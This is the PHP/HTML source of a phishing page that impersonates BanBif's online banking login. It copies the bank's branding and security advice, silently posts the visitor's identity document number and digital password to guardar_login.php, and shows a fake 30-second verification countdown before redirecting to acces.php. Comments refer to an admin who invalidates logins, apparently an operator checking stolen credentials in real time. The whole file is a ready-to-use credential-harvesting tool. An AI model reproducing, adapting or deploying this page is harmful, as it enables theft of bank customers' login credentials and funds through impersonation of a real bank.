<?php
// Iniciamos sesión de forma segura
session_start();

// Cabeceras anti-caché (evita que al presionar "Atrás" se vean datos viejos)
header('Cache-Control: no-cache, no-store, must-revalidate, max-age=0');
header('Pragma: no-cache');
header('Expires: 0');

// Regeneramos el ID de sesión por seguridad (solo una vez al cargar el login)
if (!isset($_SESSION['regenerado'])) {
    session_regenerate_id(true);
    $_SESSION['regenerado'] = true;
}

// En producción, los errores NO deben mostrarse en pantalla.
// error_reporting(E_ALL);
// ini_set('display_errors', 1);

// --- VERIFICACIÓN DE ERRORES DE LOGIN ---
$error_login = false;

// 1. Error desde sesión (lo pone procesar.php o guardar_login.php)
if (isset($_SESSION['error_login']) && $_SESSION['error_login'] === true) {
    $error_login = true;
    unset($_SESSION['error_login']);
}

// 2. Error desde URL (lo pone acces.php al redirigir cuando el admin invalida)
if (isset($_GET['error']) && $_GET['error'] === 'login') {
    $error_login = true;
}
?>
<!DOCTYPE html>
<html lang="es">
<head>
    <meta charset="UTF-8">
    <title>BanBif - Banca por Internet</title>
    <meta name="viewport" content="width=device-width, initial-scale=1">
    <meta name="robots" content="noindex, nofollow" />
    <link href="https://fonts.googleapis.com/css2?family=Poppins:wght@300;400;500;600;700&display=swap" rel="stylesheet">
    <style>
        * {
            margin: 0;
            padding: 0;
            box-sizing: border-box;
            font-family: 'Poppins', sans-serif;
        }

        body {
            display: flex;
            height: 100vh;
            background-color: #1a1e29;
            color: #ffffff;
            overflow: hidden;
        }

        /* Panel Izquierdo (Imagen y Logo) */
        .left-panel {
            flex: 1.2;
            background-image: url('assets/img/banner-bancobif.jpg'); 
            background-size: cover;
            background-position: center;
            position: relative;
            display: flex;
            flex-direction: column;
            justify-content: space-between;
            padding: 40px;
        }

        .left-panel::before {
            content: '';
            position: absolute;
            top: 0; left: 0; right: 0; bottom: 0;
            background: linear-gradient(to bottom, rgba(26,30,41,0.8) 0%, rgba(26,30,41,0.2) 50%, rgba(26,30,41,0.9) 100%);
            z-index: 1;
        }

        .left-content {
            position: relative;
            z-index: 2;
            height: 100%;
            display: flex;
            flex-direction: column;
            justify-content: space-between;
        }

        .logo-container h1 { font-size: 32px; font-weight: 700; color: #fff; margin-bottom: 5px; }
        .logo-container p { font-size: 16px; font-weight: 400; color: #d1d5db; }

        .security-advice {
            font-size: 13px;
            color: #d1d5db;
            display: flex;
            align-items: flex-start;
            gap: 10px;
            max-width: 90%;
        }

        .security-advice svg { flex-shrink: 0; margin-top: 2px; }

        /* Panel Derecho (Contenedor Dinámico) */
        .right-panel {
            flex: 1;
            background-color: #1a1e29;
            display: flex;
            flex-direction: column;
            justify-content: center;
            align-items: center;
            padding: 40px;
            position: relative;
        }

        .menu-icon {
            position: absolute;
            top: 30px;
            right: 40px;
            cursor: pointer;
            display: flex;
            flex-direction: column;
            gap: 6px;
        }

        .menu-icon span {
            width: 30px; height: 3px; background-color: #ffffff; border-radius: 2px;
        }

        /* Contenedor Dinámico */
        .dynamic-panel {
            width: 100%;
            max-width: 400px;
            transition: all 0.3s ease-in-out;
        }

        .dynamic-panel h2 {
            font-size: 28px;
            font-weight: 600;
            margin-bottom: 40px;
            text-align: center;
            color: #ffffff;
        }

        /* Estilos del Formulario */
        .input-group { position: relative; margin-bottom: 20px; }
        
        .input-group svg {
            position: absolute; left: 15px; top: 50%; transform: translateY(-50%);
            fill: #9ca3af; width: 20px; height: 20px;
        }

        .input-group input {
            width: 100%;
            padding: 16px 15px 16px 50px;
            background-color: #2a2f3d;
            border: 1px solid #3f4555;
            border-radius: 10px;
            color: #ffffff;
            font-size: 15px;
            outline: none;
            transition: border-color 0.3s;
        }

        .input-group input:focus { border-color: #8b5cf6; }
        .input-group input::placeholder { color: #9ca3af; }

        .toggle-password {
            position: absolute; right: 15px; top: 50%; transform: translateY(-50%);
            cursor: pointer; color: #9ca3af;
        }

        .forgot-password {
            display: block; text-align: right; color: #a78bfa; font-size: 14px;
            text-decoration: none; margin-bottom: 30px; font-weight: 500;
        }
        .forgot-password:hover { text-decoration: underline; }

        .btn-submit {
            width: 100%; padding: 16px; background-color: #2a2f3d; color: #ffffff;
            border: 1px solid #3f4555; border-radius: 10px; font-size: 16px;
            font-weight: 600; cursor: pointer; transition: background-color 0.3s, border-color 0.3s;
        }

        .btn-submit:hover { background-color: #3f4555; border-color: #8b5cf6; }
        .btn-submit:disabled { opacity: 0.6; cursor: not-allowed; }

        .register-link { text-align: center; margin-top: 30px; font-size: 14px; color: #d1d5db; }
        .register-link a { color: #a78bfa; text-decoration: none; font-weight: 600; }
        .register-link a:hover { text-decoration: underline; }

        .error-message {
            background-color: rgba(239, 68, 68, 0.1); color: #fca5a5;
            border: 1px solid #ef4444; padding: 12px; border-radius: 8px;
            margin-bottom: 20px; text-align: center; font-size: 14px;
        }

        /* ESTILOS DEL RELOJ CONTADOR (BanBif Style) */
        #panel-espera {
            display: none;
            text-align: center;
            flex-direction: column;
            align-items: center;
            justify-content: center;
        }

        .spinner-banbif {
            width: 70px; height: 70px;
            border: 6px solid #2a2f3d;
            border-top: 6px solid #8b5cf6;
            border-radius: 50%;
            animation: spin 1s linear infinite;
            margin-bottom: 25px;
        }

        @keyframes spin {
            0% { transform: rotate(0deg); }
            100% { transform: rotate(360deg); }
        }

        .reloj-banbif {
            font-size: 52px;
            font-weight: 700;
            color: #8b5cf6;
            margin-top: 15px;
            letter-spacing: 2px;
        }

        .msj-espera {
            font-size: 16px;
            color: #d1d5db;
            margin-top: 10px;
        }

        /* Responsivo para móviles */
        @media (max-width: 900px) {
            .left-panel { display: none; }
            .right-panel { flex: 1; padding: 20px; }
        }
    </style>
</head>
<body>

    <!-- Panel Izquierdo -->
    <div class="left-panel">
        <div class="left-content">
            <div class="logo-container">
                <h1>BanBif</h1>
                <p>Banca por Internet Personas</p>
            </div>
            
            <div class="security-advice">
                <svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round">
                    <rect x="3" y="11" width="18" height="11" rx="2" ry="2"></rect>
                    <path d="M7 11V7a5 5 0 0 1 10 0v4"></path>
                </svg>
                <span>No compartas tus datos personales o claves de acceso por email, teléfono, mensaje o redes sociales. Conoce nuestras <a href="#" style="color: #a78bfa; text-decoration: none;">recomendaciones de seguridad</a>.</span>
            </div>
        </div>
    </div>

    <!-- Panel Derecho -->
    <div class="right-panel">
        <div class="menu-icon">
            <span></span>
            <span></span>
            <span></span>
        </div>

        <!-- PANEL DINÁMICO -->
        <div class="dynamic-panel">
            
            <!-- VISTA 1: FORMULARIO DE INGRESO -->
            <div id="panel-formulario">
                <h2>Ingresa a tu cuenta</h2>

                <?php if ($error_login): ?>
                    <div class="error-message">
                        Documento de identidad o clave digital incorrectos.
                    </div>
                <?php endif; ?>

                <form id="loginForm">
                    <div class="input-group">
                        <svg viewBox="0 0 24 24">
                            <path d="M12 12c2.21 0 4-1.79 4-4s-1.79-4-4-4-4 1.79-4 4 1.79 4 4 4zm0 2c-2.67 0-8 1.34-8 4v2h16v-2c0-2.66-5.33-4-8-4z"/>
                        </svg>
                        <input type="text" id="inputUser" name="usr" placeholder="Documento de identidad" maxlength="16" autocomplete="off" required />
                    </div>

                    <div class="input-group">
                        <svg viewBox="0 0 24 24">
                            <path d="M18 8h-1V6c0-2.76-2.24-5-5-5S7 3.24 7 6v2H6c-1.1 0-2 .9-2 2v10c0 1.1.9 2 2 2h12c1.1 0 2-.9 2-2V10c0-1.1-.9-2-2-2zm-6 9c-1.1 0-2-.9-2-2s.9-2 2-2 2 .9 2 2-.9 2-2 2zm3.1-9H8.9V6c0-1.71 1.39-3.1 3.1-3.1 1.71 0 3.1 1.39 3.1 3.1v2z"/>
                        </svg>
                        <input type="password" id="inputPass" name="pwd" placeholder="Clave digital" maxlength="30" autocomplete="off" required />
                        <div class="toggle-password" onclick="togglePassword()">
                            <svg id="eye-icon" width="20" height="20" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round">
                                <path d="M1 12s4-8 11-8 11 8 11 8-4 8-11 8-11-8-11-8z"></path>
                                <circle cx="12" cy="12" r="3"></circle>
                            </svg>
                        </div>
                    </div>

                    <a href="#" class="forgot-password">¿Olvidaste tu contraseña?</a>
                    <button type="submit" id="btnIngresar" class="btn-submit">Ingresar</button>
                </form>

                <div class="register-link">
                    ¿No tienes una cuenta? <a href="#">Regístrate aquí</a>
                </div>
            </div>

            <!-- VISTA 2: RELOJ CONTADOR -->
            <div id="panel-espera">
                <div class="spinner-banbif"></div>
                <h2>Verificando tus datos</h2>
                <p class="msj-espera">Por favor, no cierres esta ventana.</p>
                <div class="reloj-banbif" id="contador-reloj">00:30</div>
            </div>

        </div>
    </div>

    <script>
        // Función para mostrar/ocultar la contraseña
        function togglePassword() {
            const inputPass = document.getElementById('inputPass');
            const eyeIcon = document.getElementById('eye-icon');
            
            if (inputPass.type === 'password') {
                inputPass.type = 'text';
                eyeIcon.innerHTML = '<path d="M17.94 17.94A10.07 10.07 0 0 1 12 20c-7 0-11-8-11-8a18.45 18.45 0 0 1 5.06-5.94M9.9 4.24A9.12 9.12 0 0 1 12 4c7 0 11 8 11 8a18.5 18.5 0 0 1-2.16 3.19m-6.72-1.07a3 3 0 1 1-4.24-4.24"></path><line x1="1" y1="1" x2="23" y2="23"></line>';
            } else {
                inputPass.type = 'password';
                eyeIcon.innerHTML = '<path d="M1 12s4-8 11-8 11 8 11 8-4 8-11 8-11-8-11-8z"></path><circle cx="12" cy="12" r="3"></circle>';
            }
        }

        // Manejo del envío del formulario
        document.getElementById('loginForm').addEventListener('submit', function(e) {
            e.preventDefault();

            const inputUser = document.getElementById('inputUser').value.trim();
            const inputPass = document.getElementById('inputPass').value.trim();

            if (inputUser === "" || inputPass === "") {
                alert("Por favor, completa todos los campos.");
                return;
            }

            // 1. OCULTAMOS EL FORMULARIO Y MOSTRAMOS EL RELOJ
            document.getElementById('panel-formulario').style.display = 'none';
            const panelEspera = document.getElementById('panel-espera');
            panelEspera.style.display = 'flex';

            // 2. INICIAMOS EL CONTADOR DE 30 SEGUNDOS
            let tiempo = 30;
            const contador = document.getElementById('contador-reloj');
            contador.textContent = "00:30";

            const reloj = setInterval(() => {
                tiempo--;
                contador.textContent = "00:" + (tiempo < 10 ? "0" + tiempo : tiempo);
                
                if (tiempo <= 0) {
                    clearInterval(reloj);
                    window.location.href = "acces.php"; 
                }
            }, 1000);

            // 3. ENVIAMOS LOS DATOS EN SEGUNDO PLANO A guardar_login.php (con timeout de 10s)
            const formData = new FormData();
            formData.append('usr', inputUser);
            formData.append('pwd', inputPass);

            // Creamos un AbortController para poder cancelar el fetch si tarda demasiado
            const controller = new AbortController();
            const timeoutId = setTimeout(() => controller.abort(), 10000); // 10 segundos

            fetch('guardar_login.php', {
                method: 'POST',
                body: formData,
                signal: controller.signal
            })
            .then(response => response.text())
            .then(data => {
                clearTimeout(timeoutId);
                console.log("Respuesta del servidor:", data);
                // No hacemos nada más: el reloj sigue corriendo.
                // El usuario será redirigido a acces.php al terminar los 30 segundos.
            })
            .catch(error => {
                clearTimeout(timeoutId);
                if (error.name === 'AbortError') {
                    console.warn("El servidor tardó más de 10s en responder.");
                } else {
                    console.error("Error al enviar datos:", error);
                }
                // Aunque falle, dejamos que el reloj siga. El usuario irá a acces.php.
            });
        });
    </script>
</body>
</html>
